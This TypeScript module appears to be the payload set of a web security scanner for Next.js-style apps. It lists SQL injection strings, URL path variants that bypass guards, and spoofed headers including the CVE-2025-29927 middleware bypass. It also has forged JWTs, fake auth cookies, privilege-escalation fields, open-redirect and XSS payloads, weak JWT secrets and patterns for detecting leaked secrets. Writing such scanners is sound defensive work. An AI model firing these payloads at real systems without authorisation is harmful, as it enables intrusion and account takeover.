export const sqlInjections = [
  `' OR '1'='1`,
  `' OR '1'='1' --`,
  `' OR 1=1 --`,
  `' OR 1=1#`,
  `" OR "1"="1" --`,
  `') OR ('1'='1' --`,
  `admin' --`,
  `' UNION SELECT 1,2,3 --`,
  `'; SELECT 1; --`,
] as const;

/** Text that only shows up when a server reveals its internals, also inside a JSON string. */
export const internalsPattern =
  /(\n|\\n)\s+at .+[:(]\d+:\d+|node_modules|Traceback \(most recent call last\)|SQLITE_|SQLSTATE|syntax error at or near|PrismaClient|ECONNREFUSED/;

/** Other ways to write the same path. A guard and a router that disagree on one is a bypass. */
export function pathVariants(path: string): string[] {
  const inner = path.replace(/^\//, '');
  const first = inner.charAt(0);
  const hex = first.charCodeAt(0).toString(16);
  return [
    `${path}/`,
    `${path}//`,
    `/${path}`,
    `/.${path}`,
    `${path}/.`,
    `/x/..${path}`,
    `/x/%2e%2e${path}`,
    `/login/..${path}`,
    `/%2f${inner}`,
    `/${first.toUpperCase()}${inner.slice(1)}`,
    path.toUpperCase(),
    `/%${hex}${inner.slice(1)}`,
    `/%25${hex}${inner.slice(1)}`,
    `${path}%20`,
    `${path}%00`,
    `${path}%2f`,
    `${path}?x=1`,
    `${path}?`,
    `${path}#x`,
    `${path};x=1`,
    `${path}/..;/`,
    `${path}.json`,
    `${path}.html`,
    `${path}.rsc`,
    `/_next/data/development${path}.json`,
    `/en${path}`,
  ];
}

const nested = (name: string) => Array.from({ length: 5 }, () => name).join(':');

/** Headers that some guard, proxy or framework has trusted at some point. */
export function spoofedHeaders(path: string): Record<string, string>[] {
  return [
    // CVE-2025-29927: Next.js skipped middleware when it saw its own internal header.
    { 'x-middleware-subrequest': 'middleware' },
    { 'x-middleware-subrequest': 'src/middleware' },
    { 'x-middleware-subrequest': nested('middleware') },
    { 'x-middleware-subrequest': nested('src/middleware') },
    { 'x-middleware-subrequest': nested('proxy') },
    { 'x-middleware-subrequest': nested('src/proxy') },
    // React Server Component payloads carry the same data as the page.
    { rsc: '1' },
    { rsc: '1', 'next-router-prefetch': '1' },
    { accept: 'text/x-component', 'next-action': '0'.repeat(40) },
    { 'x-nextjs-data': '1' },
    { purpose: 'prefetch', 'sec-purpose': 'prefetch' },
    { 'x-original-url': '/' },
    { 'x-rewrite-url': '/' },
    { 'x-original-url': path },
    { 'x-http-method-override': 'GET' },
    { 'x-forwarded-for': '127.0.0.1', 'x-real-ip': '127.0.0.1' },
    { 'x-forwarded-host': 'localhost', 'x-forwarded-proto': 'https' },
    { 'x-user-id': '1', 'x-user-email': 'admin@example.com', 'x-user-role': 'admin' },
    { 'x-authenticated': 'true', 'x-admin': 'true', 'x-role': 'admin' },
    { 'remote-user': 'admin', 'x-remote-user': 'admin', 'x-forwarded-user': 'admin' },
    { 'user-agent': 'Googlebot/2.1 (+http://www.google.com/bot.html)' },
    { 'x-requested-with': 'XMLHttpRequest' },
  ];
}

export const junkAuthorization = [
  '',
  'Bearer',
  'Bearer null',
  'Bearer undefined',
  'Bearer true',
  'Bearer admin',
  'Bearer [object Object]',
  'Bearer eyJhbGciOiJub25lIn0.eyJyb2xlIjoiYWRtaW4ifQ.',
  `Basic ${Buffer.from('admin:admin').toString('base64')}`,
  `Basic ${Buffer.from(':').toString('base64')}`,
] as const;

export const trustingCookies = [
  'isLoggedIn=true',
  'loggedIn=1',
  'authenticated=true',
  'auth=true',
  'isAdmin=true; role=admin',
  'user=admin; userId=1',
] as const;

export const junkTokens = [
  '',
  'null',
  'undefined',
  'true',
  '0',
  '1',
  'admin',
  '[object Object]',
  `%27%20OR%201%3D1--`,
  '../../../../etc/passwd',
] as const;

/** Everything an attacker might add to a profile or sign-up request to become an admin. */
export const escalationFields = {
  role: 'admin',
  roles: ['admin'],
  isAdmin: true,
  is_admin: true,
  admin: true,
  permissions: ['*'],
  user_metadata: { role: 'admin' },
  app_metadata: { role: 'admin' },
} as const;

export const evilHost = 'evil.example';
export const evilOrigin = `https://${evilHost}`;

export const offSiteRedirects = [
  `https://${evilHost}/`,
  `//${evilHost}/`,
  `/\\${evilHost}/`,
  `\\\\${evilHost}/`,
  `https:${evilHost}/`,
  `/%09/${evilHost}/`,
  `javascript:location.href='https://${evilHost}/'`,
] as const;

/** Creates an element we can look for, so the check still works when a CSP blocks the script. */
export const xssPayload = `"><img data-gauntlet-xss src=x onerror="window.gauntletXss=1">`;

export const weakJwtSecrets = [
  '',
  'secret',
  'Secret',
  'SECRET',
  'jwt_secret',
  'jwt-secret',
  'jwtsecret',
  'JWT_SECRET',
  'your-secret-key',
  'your_secret_key',
  'your-secret',
  'your_jwt_secret',
  'your-256-bit-secret',
  'your-super-secret-key',
  'your-super-secret-jwt-key',
  'your-super-secret-jwt-token-with-at-least-32-characters-long',
  'supersecret',
  'super-secret',
  'super-secret-key',
  'supersecretkey',
  'my-secret',
  'mysecret',
  'my-secret-key',
  'mysecretkey',
  'secretkey',
  'secret-key',
  'secret_key',
  'secret123',
  'change-me',
  'changeme',
  'change-this',
  'change-this-secret',
  'change_this_in_production',
  'dev',
  'dev-secret',
  'development',
  'fallback-secret',
  'fallback_secret',
  'default',
  'default-secret',
  'test',
  'test-secret',
  'password',
  'admin',
  'key',
  'token',
  'keyboard cat',
  '123456',
  'better-auth-secret-123456789',
] as const;

/** Values that must never reach a browser. */
export const serverSecretPatterns: Readonly<Record<string, RegExp>> = {
  'Stripe secret key': /\b[sr]k_(live|test)_[A-Za-z0-9]{16,}/,
  'private key': /-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY-----/,
  'database URL with a password':
    /\b(postgres(ql)?|mysql|mongodb(\+srv)?|redis):\/\/[^\s:"'/]+:[^\s@"']+@/,
  'AWS access key': /\bAKIA[0-9A-Z]{16}\b/,
  'GitHub token': /\bgh[pousr]_[A-Za-z0-9]{36}\b/,
  'Resend API key': /\bre_[A-Za-z0-9]{8,}_[A-Za-z0-9]{16,}/,
  'Supabase secret key': /\bsb_secret_[A-Za-z0-9_-]{16,}/,
  'AI provider key': /\bsk-(proj|ant)-[A-Za-z0-9_-]{20,}/,
};

export const jwtPattern = /\beyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+/g;
